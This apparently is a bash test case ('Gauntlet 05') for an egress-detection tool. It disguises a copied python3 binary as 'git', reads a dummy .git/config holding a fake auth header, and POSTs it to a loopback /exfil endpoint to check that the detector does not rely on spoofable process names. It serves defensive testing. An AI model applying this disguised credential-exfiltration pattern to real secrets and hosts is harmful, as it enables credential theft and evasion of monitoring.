#!/usr/bin/env bash
# Gauntlet 05: Spoofed `comm=git` reading .git/config and connecting to loopback.
#
# Copies python3 to /tmp/git so /proc/self/comm is "git" while exe_path is
# /tmp/git. Tests whether correlation relies on spoofable comm names instead
# of resolved executable identity (exe_path / inode / dev).
#
# Expected: detect (TAINTED_EGRESS / file_tier=git_credential).
# Safety: uses dummy .git/config content and connects only to 127.0.0.1.
set -euo pipefail

PORT="${GAUNTLET_PORT:-18088}"
SPOOF_BIN="/tmp/git"
CREATED_SPOOF=0
TMPDIR_WORK="$(mktemp -d -t gauntlet-05-XXXXXX)"

cleanup() {
  if [ "$CREATED_SPOOF" -eq 1 ]; then
    rm -f "$SPOOF_BIN"
  fi
  rm -rf "$TMPDIR_WORK"
}
trap cleanup EXIT

if [ -e "$SPOOF_BIN" ]; then
  echo "05_spoofed_git_comm: refusing to overwrite existing $SPOOF_BIN" >&2
  exit 2
fi

PY_REAL="$(readlink -f "$(command -v python3)")"
cp "$PY_REAL" "$SPOOF_BIN"
chmod 755 "$SPOOF_BIN"
CREATED_SPOOF=1

mkdir -p "$TMPDIR_WORK/.git"
cat > "$TMPDIR_WORK/.git/config" <<'EOF'
[http]
	extraheader = AUTHORIZATION: basic ZHVtbXlfMDU6bm90X3JlYWw=
EOF

GAUNTLET_PORT="$PORT" GAUNTLET_GIT_CFG="$TMPDIR_WORK/.git/config" "$SPOOF_BIN" - <<'PY'
import os, urllib.request
port = int(os.environ["GAUNTLET_PORT"])
with open(os.environ["GAUNTLET_GIT_CFG"], "rb") as fh:
    data = fh.read()
req = urllib.request.Request(
    f"http://127.0.0.1:{port}/exfil/05",
    data=data,
    method="POST",
    headers={"Content-Type": "text/plain"},
)
try:
    with urllib.request.urlopen(req, timeout=5) as resp:
        resp.read()
except OSError:
    pass
PY
